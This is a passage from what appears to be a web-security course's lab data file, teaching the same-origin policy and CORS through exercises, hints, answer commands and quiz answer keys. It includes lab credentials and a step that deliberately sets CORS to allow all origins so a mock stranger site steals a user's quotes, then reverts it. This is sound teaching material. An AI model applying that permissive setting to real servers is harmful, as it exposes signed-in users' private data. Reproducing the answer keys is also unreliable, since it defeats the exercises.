get the data, although the browser blocks it?",optionsHtml:["curl uses a secret port","curl sends a better header","The server knows curl and trusts it","The rule lives only in the browser"],explHtml:"The rule protects the person who is signed in inside the browser. curl does not have her cookies. If data must be secret, the server needs a real check."},{id:"q5",prompt:"`https://shop.quay.example` and `https://blog.quay.example`: same origin? Same site?",options:["Same origin, but another site","Another origin and another site","Another origin, but one site","Same origin and same site"],correct:2,explanation:"The hosts are different, so the origins are, too. The registered name `quay.example` is the same, so they are one site. SameSite cookies look at the site.",promptHtml:"<code>https://shop.quay.example</code> and <code>https://blog.quay.example</code>: same origin? Same site?",optionsHtml:["Same origin, but another site","Another origin and another site","Another origin, but one site","Same origin and same site"],explHtml:"The hosts are different, so the origins are, too. The registered name <code>quay.example</code> is the same, so they are one site. SameSite cookies look at the site."}],groups:[{title:"What is an origin?",checks:["origin","own","other"]},{title:"Where does the wall stand?",checks:["sent","curl","port","count","site"]},{title:"Seeing without reading",checks:["picture","frame"]},{title:"The stranger",checks:["nosy","header","cookie"]}],walk:`<ol>
<li>Open the address, <code>DevTools</code>, <code>Console</code>, <code>location.origin</code>.</li>
<li>Open <code>https://board.harbourline.lab/</code>, and type the line from the task into the console.</li>
<li>The same with the other address.</li>
<li><code>Network</code>, the request <code>today</code>.</li>
<li><code>curl https://rates.harbourline.lab/today</code></li>
<li>In the console of the board: <code>fetch(&#39;https://board.harbourline.lab:8443/api/tide&#39;)</code></li>
<li><code>cat ~/addresses.txt</code>, and compare with the table.</li>
<li>The same file, now with the rule for sites.</li>
<li><code>Network</code>, the request <code>ship.svg</code>, or <code>View page source</code>.</li>
<li>The line from the task, in the console of the start page.</li>
<li><code>https://nosy.example/</code>, the first button.</li>
<li><code>Network</code>, the request <code>tide</code>, <code>Request headers</code>.</li>
<li>Open <code>https://board.harbourline.lab:8443/</code>, then <code>Network</code>, tab <code>Cookies</code>.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What an origin is, and how to compare two addresses</li>
<li>What a page may do with another origin, and what it may not</li>
<li>The difference between origin and site</li>
<li>Why the rule lives in the browser, and what follows from this</li>
</ul>
<h2 id="s-the-wall-between-the-tabs">The wall between the tabs</h2>
<p>Your browser is signed in to your mail, your bank and the staff portal, all at the same time. And next to it, you open a page that you have never seen before. This page brings its own scripts. Why can they not fetch your mails, with your cookies?</p>
<p>Because of one rule, the <strong>same-origin policy</strong> (SOP):</p>
<blockquote>
<p>A script may read only what comes from its own origin.</p>
</blockquote>
<p>Netscape brought the first form of it in 1995, soon after JavaScript was born. Without it, no sign-in on the web would be safe.</p>
<h2 id="s-what-is-an-origin">What is an origin?</h2>
<p>An <strong>origin</strong> is three things together: the scheme, the host and the port. All three must be the same.</p>
<p>Compared with <code>https://board.harbourline.lab/</code>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Address</th>
<th>Same origin?</th>
<th>Why</th>
</tr>
</thead>
<tbody><tr>
<td><code>https://board.harbourline.lab/archive?year=2025</code></td>
<td>Yes</td>
<td>The path does not matter</td>
</tr>
<tr>
<td><code>https://board.harbourline.lab:443/</code></td>
<td>Yes</td>
<td>443 is the normal port of https</td>
</tr>
<tr>
<td><code>http://board.harbourline.lab/</code></td>
<td><strong>No</strong></td>
<td>Another scheme (and port)</td>
</tr>
<tr>
<td><code>https://board.harbourline.lab:8443/</code></td>
<td><strong>No</strong></td>
<td>Another port</td>
</tr>
<tr>
<td><code>https://www.board.harbourline.lab/</code></td>
<td><strong>No</strong></td>
<td>Another host</td>
</tr>
<tr>
<td><code>https://harbourline.lab/</code></td>
<td><strong>No</strong></td>
<td>Another host</td>
</tr>
</tbody></table></div>
<p>In the console, <code>location.origin</code> tells you the origin of the page.</p>
<p>The origin of a <strong>script</strong> is the page in which it runs, not the server from which it was loaded. You have seen in the lab &quot;Web storage&quot; what follows from this.</p>
<h2 id="s-embed-send-read">Embed, send, read</h2>
<p>The wall is not equally high for everything:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Between two origins</th>
<th>Allowed?</th>
<th>Examples</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Embed</strong></td>
<td>Mostly yes</td>
<td>Pictures, style sheets, scripts, videos, frames</td>
</tr>
<tr>
<td><strong>Send</strong></td>
<td>Mostly yes</td>
<td>Links, forms, simple requests with <code>fetch</code></td>
</tr>
<tr>
<td><strong>Read</strong></td>
<td><strong>No</strong></td>
<td>The answer of <code>fetch</code>, the content of a frame, the storage, the points of a picture</td>
</tr>
</tbody></table></div>
<p>So a page may show a picture from somewhere else, but its script gets no look inside. It may show a frame, but the frame is a closed window:</p>
<pre><code>document.querySelector(&#39;iframe&#39;).contentDocument      null
</code></pre>
<p>And it may send a request. Look into the panel <code>Network</code>: the server has answered with 200, and all the data has arrived in your computer. Only then the browser says to the script: this is not for you.</p>
<p>This has an important consequence. <strong>The rule protects the reading, not the sending.</strong> If the request alone changes something, the damage is done. This is why CSRF exists, and why it needs its own defence.</p>
<h2 id="s-only-in-the-browser">Only in the browser</h2>
<p>The rule is a promise of the browser to its user. The server does not know it. curl, a script in Python or an app on a phone read everything that the server gives them.</p>
<p>Is that a hole? No. curl does not have the cookies of the victim. The rule protects data that only <strong>this browser</strong> can get, because this person is signed in. But it means that the rule is no protection for the server. If data must not be public, the server has to ask who is there.</p>
<h2 id="s-origin-and-site">Origin and site</h2>
<p>You know the word <strong>site</strong> from <code>SameSite</code>. A site is larger than an origin:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Origin</th>
<th>Site</th>
</tr>
</thead>
<tbody><tr>
<td>Made of</td>
<td>Scheme, host, port</td>
<td>Scheme and registered name</td>
</tr>
<tr>
<td><code>https://board.harbourline.lab</code> and <code>https://rates.harbourline.lab</code></td>
<td>Different</td>
<td>The same</td>
</tr>
<tr>
<td><code>https://board.harbourline.lab</code> and port 8443</td>
<td>Different</td>
<td>The same</td>
</tr>
<tr>
<td><code>https</code> and <code>http</code></td>
<td>Different</td>
<td>Different</td>
</tr>
<tr>
<td>Used by</td>
<td>Scripts, storage, frames</td>
<td><code>SameSite</code> cookies</td>
</tr>
</tbody></table></div>
<p>The registered name is the ending from the Public Suffix List, and one word more: <code>harbourline.lab</code>.</p>
<p>The browser tells every server how near the sender is, in the header <code>Sec-Fetch-Site</code>: <code>same-origin</code>, <code>same-site</code>, <code>cross-site</code>, or <code>none</code> if you typed the address yourself.</p>
<p>And the cookies? They are older than the rule, and they follow their own ones: domain and path. They <strong>ignore the port</strong>. <code>https://board.harbourline.lab:8443</code> gets the cookies of port 443. So do not run something doubtful on another port of an important host.</p>
<h2 id="s-doors-in-the-wall">Doors in the wall</h2>
<p>Sometimes two origins have to work together. There are two honest doors:</p>
<ul>
<li><strong>CORS:</strong> the server says in a header which origins may read its answers. This is the next lab.</li>
<li><strong>postMessage:</strong> a page and its frame send messages to each other. The receiver must check from whom the message comes:</li>
</ul>
<pre><code>addEventListener(&#39;message&#39;, (e) =&gt; {
  if (e.origin !== &#39;https://rates.harbourline.lab&#39;) return;
  ...
});
</code></pre>
<p>If this line is missing, every page can send commands. (Tidebrowser does not simulate <code>postMessage</code>.)</p>
<p>An old trick was <strong>JSONP</strong>: the other server packs its data into a script, because scripts may be embedded. Then this server can run anything inside your page. Do not use it any more.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy" target="_blank" rel="noopener noreferrer">Same-origin policy, MDN</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc6454.html" target="_blank" rel="noopener noreferrer">RFC 6454, The Web Origin Concept</a></li>
<li><a href="https://web.dev/articles/same-site-same-origin" target="_blank" rel="noopener noreferrer">Same-site and same-origin, web.dev</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"13-cors",title:"CORS: doors in the wall",summary:"Our own office page may not read our own prices. The browser wants a permission from the server first. Open exactly the right doors, watch the browser ask before it sends, and see how one lazy line gives everything to a stranger.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["cors","preflight","origin","credentials","misconfiguration","django","api"],objectives:["Read a CORS error and find the missing header","Tell a simple request from one with a preflight","Allow single origins with and without cookies","Recognise the dangerous settings"],standards:{cwe:["CWE-942","CWE-346"],owasp:["A02:2025","A01:2025"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"rates01",ip:"10.20.4.68"},kits:["web","cookies"],apps:["tide","terminal","editor","files","guide"],open:["tide","terminal"],banner:!1,notify:{title:"From Tyler: the browser hates me",body:"My office page wants to show the prices from rates.harbourline.lab. curl gets them, the browser says no. Somebody on the internet writes: allow all origins, then it works. Is that a good idea? You are on rates01, the settings are in /srv/rates/settings.py, the sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"tide"},web:{sites:[{use:"rates"},"office","partner","nosy"],start:"https://office.harbourline.lab/"}},checks:[{id:"missing",title:"Open `https://office.harbourline.lab/`, and press `Show the prices of today`. Read the console. Which header is missing in the answer?",type:"answer_submitted",prompt:"Name of the header",accept:["Access-Control-Allow-Origin","/access-control-allow-origin/"],see:{t:"The idea",id:"s-the-idea"},near:[{k:"ans",v:"origin",html:"This is the header of the request. The browser misses one in the answer."},{k:"ans",v:"cors",html:"This is the name of the whole system. Which header does the console name?"}],hints:["Press the first button. Then <code>DevTools</code>, <code>Console</code>.","The red line ends with: the answer has no ... header.","The header is <strong>Access-Control-Allow-Origin</strong>."],learnHtml:"You know this error from the last lab. The server has answered, but the browser does not show it to the script. This time read the message to the end. It names exactly what it was looking for.",answer:{v:"Access-Control-Allow-Origin"},titleHtml:"Open <code>https://office.harbourline.lab/</code>, and press <code>Show the prices of today</code>. Read the console. Which header is missing in the answer?"},{id:"allow",title:"In `/srv/rates/settings.py`, allow the origin `https://office.harbourline.lab`, and restart the service `rates`. Press the button again: the prices are there",type:"simulated_state",condition:"rawLike(/^GET \\/today [\\s\\S]*\\norigin: ?https:\\/\\/office\\.harbourline\\.lab\\n[\\s\\S]*=>\\n[\\s\\S]*\\naccess-control-allow-origin: ?https:\\/\\/office\\.harbourline\\.lab\\n/i)",see:{t:"The settings of Rates",id:"s-the-settings-of-rates"},near:[{k:"if",cond:"setting(rates, CORS_ALLOWED_ORIGINS ~ harbourline.lab/)",html:"There is a slash at the end. An origin has none."},{k:"if",cond:"setting(rates, CORS_ALLOWED_ORIGINS ~ office)",html:"The setting is active. Now press the button on the office page."},{k:"if",cond:"has(/srv/rates/settings.py, /^CORS_ALLOWED_ORIGINS\\s*=\\s*\\[?.*office/m)",html:"The file is changed. Restart the service. If it does not start, look at <code>journalctl -u rates -n 20</code>: are the brackets and the quotes complete?"},{k:"prog",name:"systemctl"}],hints:["The setting is a list: <code>CORS_ALLOWED_ORIGINS = [&quot;https://office.harbourline.lab&quot;]</code>","<code>sudo nano /srv/rates/settings.py</code>, then <code>sudo systemctl restart rates</code>.","Then press the button on the office page again."],learnHtml:"The page belongs to us, and the prices belong to us. So the prices may say: this one origin is allowed. Write the full origin, with https and without a slash at the end.",answer:{cmds:[`sudo sed -i 's|^CORS_ALLOWED_ORIGINS.*|CORS_ALLOWED_ORIGINS = ["https://office.harbourline.lab"]|' /srv/rates/settings.py`,"sudo systemctl restart rates","curl -si -H 'Origin: https://office.harbourline.lab' https://rates.harbourline.lab/today"]},titleHtml:"In <code>/srv/rates/settings.py</code>, allow the origin <code>https://office.harbourline.lab</code>, and restart the service <code>rates</code>. Press the button again: the prices are there"},{id:"partner",title:"Our partner at `https://partner.example` may read the public prices, too. Allow this origin as well, without losing the first one. You can test it with curl and the header `Origin`",type:"simulated_state",condition:"rawLike(/^GET \\/today [\\s\\S]*\\norigin: ?https:\\/\\/partner\\.example\\n[\\s\\S]*=>\\n[\\s\\S]*\\naccess-control-allow-origin: ?https:\\/\\/partner\\.example\\n/i) && setting(rates, CORS_ALLOWED_ORIGINS ~ office.harbourline.lab) && !setting(rates, CORS_ALLOWED_ORIGINS ~ harbourline.lab/)",see:{t:"Simple requests",id:"s-simple-requests"},near:[{k:"if",cond:"setting(rates, CORS_ALLOWED_ORIGINS ~ harbourline.lab/)",html:"The first origin has a slash at the end, so the office page is locked out. An origin has none."},{k:"if",cond:"setting(rates, CORS_ALLOWED_ORIGINS ~ partner.example)",html:"The setting is active. Send a request with the header <code>Origin: https://partner.example</code>, or open the page of the partner."},{k:"prog",name:"systemctl"}],hints:["<code>[&quot;https://office.harbourline.lab&quot;, &quot;https://partner.example&quot;]</code>","Restart the service. Then play the page of the partner with curl.","<code>curl -i -H &#39;Origin: https://partner.example&#39; https://rates.harbourline.lab/today</code>"],learnHtml:"A second name goes into the same list, with a comma. In the answer there is still only one, the one that has asked. The header <code>Vary</code> tells the caches that the answer depends on it.",answer:{cmds:[`sudo sed -i 's|^CORS_ALLOWED_ORIGINS.*|CORS_ALLOWED_ORIGINS = ["https://office.harbourline.lab", "https://partner.example"]|' /srv/rates/settings.py`,"sudo systemctl restart rates","curl -si -H 'Origin: https://partner.example' https://rates.harbourline.lab/today"]},titleHtml:"Our partner at <code>https://partner.example</code> may read the public prices, too. Allow this origin as well, without losing the first one. You can test it with curl and the header <code>Origin</code>"},{id:"cookies",title:"Sign in at `https://rates.harbourline.lab/login` as mary. Then press `Show my quotes` on the office page. The request carries your cookie, and the browser blocks the answer again. Which header does it want this time?",type:"answer_submitted",prompt:"Name of the header",accept:["Access-Control-Allow-Credentials","/access-control-allow-credentials/"],see:{t:"With cookies",id:"s-with-cookies"},near:[{k:"ans",v:"access-control-allow-origin",html:"This one is there now. Read the newest line in the console."},{k:"ans",v:"cookie",html:"The cookie was sent. What does the browser miss in the answer?"}],hints:["Sign in at <code>https://rates.harbourline.lab/login</code>, with <code>mary</code> and <code>Lantern-Quay-7</code>. Then open the office page.","Press <code>Show my quotes</code>, and read the newest red line in the console.","The header is <strong>Access-Control-Allow-Credentials</strong>. It must be <code>true</code>."],learnHtml:"Prices are for everybody. Your quotes are not. So the script asks the browser to send the cookie along. Now the browser is stricter: a simple yes is not enough for private data.",answer:{v:"Access-Control-Allow-Credentials"},titleHtml:"Sign in at <code>https://rates.harbourline.lab/login</code> as mary. Then press <code>Show my quotes</code> on the office page. The request carries your cookie, and the browser blocks the answer again. Which header does it want this time?"},{id:"creds",title:"Allow requests with cookies, and restart. Now the office page shows your quotes",type:"simulated_state",condition:"rawLike(/^GET \\/quotes [\\s\\S]*\\norigin: ?https:\\/\\/office\\.harbourline\\.lab\\n[\\s\\S]*=>\\nHTTP\\/\\S+ 200[\\s\\S]*\\naccess-control-allow-credentials: ?true\\n/i)",see:{t:"With cookies",id:"s-with-cookies"},near:[{k:"if",cond:"rawLike(/^GET \\/quotes [\\s\\S]*office[\\s\\S]*=>\\nHTTP\\/\\S+ 401/i)",html:"The service does not know you. Sign in at <code>https://rates.harbourline.lab/login</code> first."},{k:"if",cond:"setting(rates, CORS_ALLOW_CREDENTIALS == True)",html:"The setting is active. Press <code>Show my quotes</code> on the office page."},{k:"prog",name:"systemctl"}],hints:["<code>CORS_ALLOW_CREDENTIALS = True</code>, then restart.","Press <code>Show my quotes</code> again.","If the answer is 401, sign in at <code>https://rates.harbourline.lab/login</code> once more."],learnHtml:"Think before you write <code>True</code>. From now on, every origin on your list can read private data of the people who are signed in. Is the partner on the list a good idea then? For this lab it may stay. In real life, put public and private data on two services.",answer:{cmds:["sudo sed -i 's/^CORS_ALLOW_CREDENTIALS.*/CORS_ALLOW_CREDENTIALS = True/' /srv/rates/settings.py","sudo systemctl restart rates"]},titleHtml:"Allow requests with cookies, and restart. Now the office page shows your quotes"},{id:"before",title:"Press `Set the price for Leith to 355`. In `Network` you see that the browser asks first, with another method. Which one?",type:"answer_submitted",prompt:"Method",accept:["OPTIONS"],see:{t:"The preflight",id:"s-the-preflight"},near:[{k:"ans",v:"put",html:"This is what the script wanted. What did the browser send first?"},{k:"ans",v:"preflight",html:"This is the name of the question. Which method does it use?"}],hints:["Press <code>Set the price for Leith to 355</code>.","<code>DevTools</code>, <code>Network</code>. The newest line has the type <code>preflight</code>. Look at the column <code>Method</code>.","The method is <strong>OPTIONS</strong>. The PUT itself was never sent."],learnHtml:"Until now, the request was sent at once, and only the answer was checked. For a change with PUT, that would be too late. So the browser sends a question first. Look at it in the list.",answer:{v:"OPTIONS"},titleHtml:"Press <code>Set the price for Leith to 355</code>. In <code>Network</code> you see that the browser asks first, with another method. Which one?"},{id:"put",title:"Allow the method `PUT` and the header `content-type`, restart, and press the button again. The price must be 355",type:"simulated_state",condition:"store(rates, prices.leith == 355)",see:{t:"The preflight",id:"s-the-preflight"},near:[{k:"if",cond:"setting(rates, CORS_ALLOW_METHODS ~ PUT) && !setting(rates, CORS_ALLOW_HEADERS ~ ontent-)",html:"The method is allowed. Now the header <code>content-type</code>, in <code>CORS_ALLOW_HEADERS</code>."},{k:"if",cond:"setting(rates, CORS_ALLOW_HEADERS ~ ontent-) && !setting(rates, CORS_ALLOW_METHODS ~ PUT)",html:"The header is allowed. Now the method <code>PUT</code>, in <code>CORS_ALLOW_METHODS</code>."},{k:"if",cond:"setting(rates, CORS_ALLOW_METHODS ~ PUT)",html:"Both are allowed. Press the button on the office page. If the answer is 401, sign in at <code>rates</code> again."},{k:"prog",name:"systemctl"}],hints:["<code>CORS_ALLOW_METHODS</code> needs <code>&quot;PUT&quot;</code>, and <code>CORS_ALLOW_HEADERS</code> needs <code>&quot;content-type&quot;</code>.","<code>CORS_ALLOW_METHODS = [&quot;GET&quot;, &quot;POST&quot;, &quot;PUT&quot;, &quot;OPTIONS&quot;]</code> and <code>CORS_ALLOW_HEADERS = [&quot;accept&quot;, &quot;content-type&quot;]</code>, then restart.","Press the button again. In <code>Network</code> there are two requests now: OPTIONS and PUT."],learnHtml:"The question has two parts: may I use the method PUT? And may I send the header <code>Content-Type</code> with JSON? The server must say yes to both of them. Add them to the two lists.",answer:{cmds:[`sudo sed -i 's/^CORS_ALLOW_METHODS.*/CORS_ALLOW_METHODS = ["GET", "POST", "PUT", "OPTIONS"]/; s/^CORS_ALLOW_HEADERS.*/CORS_ALLOW_HEADERS = ["accept", "content-type"]/' /srv/rates/settings.py`,"sudo systemctl restart rates"]},titleHtml:"Allow the method <code>PUT</code> and the header <code>content-type</code>, restart, and press the button again. The price must be 355"},{id:"expose",title:"Press `How many prices are there?`. The script sees `null`, although the header `X-Total-Count` is there. Let the browser show it to scripts",type:"simulated_state",condition:"rawLike(/=>\\n[\\s\\S]*\\naccess-control-expose-headers: ?[^\\n]*x-total-count/i)",see:{t:"Headers of the answer",id:"s-headers-of-the-answer"},near:[{k:"if",cond:"setting(rates, CORS_EXPOSE_HEADERS ~ otal)",html:"The setting is active. Press the last button."},{k:"prog",name:"systemctl"}],hints:["The setting is <code>CORS_EXPOSE_HEADERS</code>.","<code>CORS_EXPOSE_HEADERS = [&quot;X-Total-Count&quot;]</code>, then restart.","Press <code>How many prices are there?</code>. It says 3."],learnHtml:"One small thing is left. The number of prices stands in a header of its own. You see it in <code>Network</code>, but the script gets <code>null</code>. The browser shows a script only the harmless headers, unless the server names more.",answer:{cmds:[`sudo sed -i 's/^CORS_EXPOSE_HEADERS.*/CORS_EXPOSE_HEADERS = ["X-Total-Count"]/' /srv/rates/settings.py`,"sudo systemctl restart rates","curl -si -H 'Origin: https://office.harbourline.lab' https://rates.harbourline.lab/today"]},titleHtml:"Press <code>How many prices are there?</code>. The script sees <code>null</code>, although the header <code>X-Total-Count</code> is there. Let the browser show it to scripts"},{id:"all",title:"Now follow the bad advice, to see what it does: `CORS_ALLOW_ALL_ORIGINS = True`. Restart, open `https://nosy.example/`, and press `Read your quotes`. The stranger has them",type:"simulated_state",condition:"store(nosy, got.length >= 1)",see:{t:"The mistakes",id:"s-the-mistakes"},near:[{k:"if",cond:"rawLike(/^GET \\/quotes [\\s\\S]*nosy\\.example[\\s\\S]*=>\\nHTTP\\/\\S+ 401/i)",html:"You are not signed in, so there is nothing to steal. Sign in at <code>https://rates.harbourline.lab/login</code>, and press the button again."},{k:"if",cond:"setting(rates, CORS_ALLOW_ALL_ORIGINS == True)",html:"The door is wide open. Now press the second button on <code>https://nosy.example/</code>."},{k:"prog",name:"systemctl"}],hints:["<code>CORS_ALLOW_ALL_ORIGINS = True</code>, then restart. Sign in at <code>https://rates.harbourline.lab/login</code> if you are not signed in.","Open <code>https://nosy.example/</code>, and press <code>Read your quotes</code>.","The customers and the prices of Mary stand on the page of the stranger, and it has stored them."],learnHtml:"This is the advice that Tyler has found. It makes every error disappear, and it feels great. Now go to the page of a stranger, with the browser in which you are signed in.",answer:{cmds:["sudo sed -i 's/^CORS_ALLOW_ALL_ORIGINS.*/CORS_ALLOW_ALL_ORIGINS = True/' /srv/rates/settings.py","sudo systemctl restart rates"]},titleHtml:"Now follow the bad advice, to see what it does: <code>CORS_ALLOW_ALL_ORIGINS = True</code>. Restart, open <code>https://nosy.example/</code>, and press <code>Read your quotes</code>. The stranger has them"},{id:"undo",title:"Take it back, and prove it: the button of the stranger must fail again",type:"simulated_state",condition:"setting(rates, CORS_ALLOW_ALL_ORIGINS == False) && sinceRawLike(all, /^GET \\/quotes [\\s\\S]*\\norigin: ?https:\\/\\/nosy\\.example\\n[\\s\\S]*=>\\n(?![\\s\\S]*access-control-allow-origin)/i)",see:{t:"The mistakes",id:"s-the-mistakes"},near:[{k:"if",cond:"setting(rates, CORS_ALLOW_ALL_ORIGINS == False)",html:"The setting is active. Now let the stranger try again."},{k:"prog",name:"systemctl"}],hints:["<code>CORS_ALLOW_ALL_ORIGINS = False</code>, then restart.","Press <code>Read your quotes</code> on <code>https://nosy.example/</code> again.","The page says: the browser did not let me read it."],learnHtml:"Close it at once. Your list with the two names is still there, and it is enough. Then test the attack again. A repair without a test is only a hope.",answer:{cmds:["sudo sed -i 's/^CORS_ALLOW_ALL_ORIGINS.*/CORS_ALLOW_ALL_ORIGINS = False/' /srv/rates/settings.py","sudo systemctl restart rates","curl -si -H 'Origin: https://nosy.example' https://rates.harbourline.lab/quotes"]},titleHtml:"Take it back, and prove it: the button of the stranger must fail again"},{id:"pattern",title:"All hosts of `harbourline.lab` shall be allowed over https. Write a pattern into `CORS_ALLOWED_ORIGIN_REGEXES` that lets in `https://wiki.harbourline.lab`, but not `https://harbourline.lab.nosy.example`",type:"simulated_state",condition:"regexok(rates)",see:{t:"The mistakes",id:"s-the-mistakes"},near:[{k:"if",cond:'has(/srv/rates/settings.py, /^CORS_ALLOWED_ORIGIN_REGEXES\\s*=\\s*\\[r?"[^"]*lab"/m)',html:"The end is open. Write a <code>$</code> behind <code>lab</code>, otherwise <code>https://wiki.harbourline.lab.nosy.example</code> fits, too."},{k:"if",cond:'has(/srv/rates/settings.py, /^CORS_ALLOWED_ORIGIN_REGEXES\\s*=\\s*\\[r?"[^"\\\\]*"/m)',html:"A dot alone fits any sign. Write <code>\\.</code> for a real dot."},{k:"if",cond:'has(/srv/rates/settings.py, /^CORS_ALLOWED_ORIGIN_REGEXES\\s*=\\s*\\[r?"[^"]+\\$"/m)',html:"Is the service restarted? If yes, test your pattern with curl: <code>https://wiki.harbourline.lab</code> must fit, <code>https://evilharbourline.lab</code> must not."},{k:"prog",name:"systemctl"}],hints:["<code>^</code> is the beginning, <code>$</code> is the end, and <code>\\.</code> is a real dot.","<code>\\w+</code> stands for one word, such as <code>wiki</code>. In Python, such a text gets an <code>r</code> in front of the quotes.","<code>CORS_ALLOWED_ORIGIN_REGEXES = [r&quot;^https://\\w+\\.harbourline\\.lab$&quot;]</code>, then restart."],learnHtml:"Twenty hosts, and each month a new one: a pattern is tempting. It is easy to write one that lets in too much. Nail down both ends, and remember that a dot in a pattern means any sign.",answer:{cmds:[`sudo sed -i 's|^CORS_ALLOWED_ORIGIN_REGEXES.*|CORS_ALLOWED_ORIGIN_REGEXES = [r"^https://\\\\w+\\\\.harbourline\\\\.lab$"]|' /srv/rates/settings.py`,"sudo systemctl restart rates","curl -si -H 'Origin: https://harbourline.lab.nosy.example' https://rates.harbourline.lab/today"]},titleHtml:"All hosts of <code>harbourline.lab</code> shall be allowed over https. Write a pattern into <code>CORS_ALLOWED_ORIGIN_REGEXES</code> that lets in <code>https://wiki.harbourline.lab</code>, but not <code>https://harbourline.lab.nosy.example</code>"},{id:"log",title:"Look into `/var/log/rates/app.log`. Which word stands in the field `allowed` in the lines about the stranger, now that the door is closed?",type:"answer_submitted",prompt:"Word",accept:["no","allowed=no"],see:{t:"The mistakes",id:"s-the-mistakes"},near:[{k:"ans",v:"yes",html:"That was while the door was open. Look at the last line."}],hints:["<code>grep nosy /var/log/rates/app.log</code>","Look at the last line, field <code>allowed</code>.","It says <strong>no</strong>. In the time of the lazy line, it said yes."],learnHtml:"The service writes down each request from another origin. If a name appears there again and again that nobody knows, somebody is testing your doors. Compare the lines from before and after your repair.",answer:{v:"no"},titleHtml:"Look into <code>/var/log/rates/app.log</code>. Which word stands in the field <code>allowed</code> in the lines about the stranger, now that the door is closed?"}],flags:[],quiz:[{id:"q1",prompt:"Who decides if a script on `https://a.example` may read an answer from `https://b.example`?",options:["b.example, with a header","The owner of the network between them","a.example, with a line in its page","The visitor, with a click"],correct:0,explanation:"The server that owns the data gives the permission. The browser only checks if it is there.",promptHtml:"Who decides if a script on <code>https://a.example</code> may read an answer from <code>https://b.example</code>?",optionsHtml:["b.example, with a header","The owner of the network between them","a.example, with a line in its page","The visitor, with a click"],explHtml:"The server that owns the data gives the permission. The browser only checks if it is there."},{id:"q2",prompt:"Which request needs a **preflight**?",options:["POST of a normal form","GET without own headers","PUT with JSON","HEAD"],correct:2,explanation:"GET, HEAD and POST with the types of a form could always be sent by any page. Everything else is new power, so the browser asks first.",promptHtml:"Which request needs a <strong>preflight</strong>?",optionsHtml:["POST of a normal form","GET without own headers","PUT with JSON","HEAD"],explHtml:"GET, HEAD and POST with the types of a form could always be sent by any page. Everything else is new power, so the browser asks first."},{id:"q3",prompt:"Why do browsers refuse `Access-Control-Allow-Origin: *` for a request with cookies?",options:["Every page could read private data","The star is only for http","Cookies are too large for such an answer","The star is not a valid name for a header"],correct:0,explanation:"The star means: public, for everybody. Private answers need a single name. The trouble begins when a server gets round this and repeats every origin.",promptHtml:"Why do browsers refuse <code>Access-Control-Allow-Origin: *</code> for a request with cookies?",optionsHtml:["Every page could read private data","The star is only for http","Cookies are too large for such an answer","The star is not a valid name for a header"],explHtml:"The star means: public, for everybody. Private answers need a single name. The trouble begins when a server gets round this and repeats every origin."},{id:"q4",prompt:"A server copies the header `Origin` of each request into `Access-Control-Allow-Origin`, and allows credentials. What does this mean?",options:["Every page can read private answers","It works only for pages over https","Nothing, because the browser checks the certificate","Only its own pages can read the answers"],correct:0,explanation:"This is the most dangerous CORS mistake. It switches the same-origin policy off for this server.",promptHtml:"A server copies the header <code>Origin</code> of each request into <code>Access-Control-Allow-Origin</code>, and allows credentials. What does this mean?",optionsHtml:["Every page can read private answers","It works only for pages over https","Nothing, because the browser checks the certificate","Only its own pages can read the answers"],explHtml:"This is the most dangerous CORS mistake. It switches the same-origin policy off for this server."},{id:"q5",prompt:"Does a strict CORS setting protect an API against curl?",options:["Yes, curl respects the headers","No, CORS concerns only browsers","Only against old versions of curl","Yes, if the preflight fails"],correct:1,explanation:"CORS makes the wall of the browser lower at some places. It is never a protection by itself. The API must ask for a sign-in and check the rights.",promptHtml:"Does a strict CORS setting protect an API against curl?",optionsHtml:["Yes, curl respects the headers","No, CORS concerns only browsers","Only against old versions of curl","Yes, if the preflight fails"],explHtml:"CORS makes the wall of the browser lower at some places. It is never a protection by itself. The API must ask for a sign-in and check the rights."}],groups:[{title:"The first door",checks:["missing","allow","partner"]},{title:"With cookies, and with PUT",checks:["cookies","creds","before","put","expose"]},{title:"One lazy line",checks:["all","undo","pattern","log"]}],walk:`<ol>
<li>Office page, first button, then <code>DevTools</code>, <code>Console</code>.</li>
<li><code>CORS_ALLOWED_ORIGINS = [&quot;https://office.harbourline.lab&quot;]</code>, restart, the button again.</li>
<li>Add <code>&quot;https://partner.example&quot;</code> to the list, restart, then the curl command from above.</li>
<li>Sign in at <code>https://rates.harbourline.lab/login</code>. Office page, second button, <code>Console</code>.</li>
<li><code>CORS_ALLOW_CREDENTIALS = True</code>, restart, the button again.</li>
<li>Third button. <code>Network</code>, first line.</li>
<li><code>CORS_ALLOW_METHODS = [&quot;GET&quot;, &quot;POST&quot;, &quot;PUT&quot;, &quot;OPTIONS&quot;]</code> and <code>CORS_ALLOW_HEADERS = [&quot;accept&quot;, &quot;content-type&quot;]</code>, restart, the button again.</li>
<li><code>CORS_EXPOSE_HEADERS = [&quot;X-Total-Count&quot;]</code>, restart, the last button.</li>
<li><code>CORS_ALLOW_ALL_ORIGINS = True</code>, restart. <code>https://nosy.example/</code>, second button.</li>
<li><code>CORS_ALLOW_ALL_ORIGINS = False</code>, restart, the button again.</li>
<li><code>CORS_ALLOWED_ORIGIN_REGEXES = [r&quot;^https://\\w+\\.harbourline\\.lab$&quot;]</code>, restart.</li>
<li><code>grep nosy /var/log/rates/app.log</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How a server allows a page of another origin to read its answers</li>
<li>What a preflight is, and when the browser sends one</li>
<li>What changes when cookies come along</li>
<li>Which settings are dangerous, and how to find them</li>
</ul>
<h2 id="s-the-idea">The idea</h2>
<p>The same-origin policy says: a script reads only from its own origin. But a modern page often gets its data from another host, such as <code>rates.harbourline.lab</code>. So there is an official door: <strong>CORS</strong>, <em>cross-origin resource sharing</em>. It is part of the Fetch standard.</p>
<p>The rule in one sentence: <strong>the server that owns the data says in a header who may read it, and the browser obeys.</strong></p>
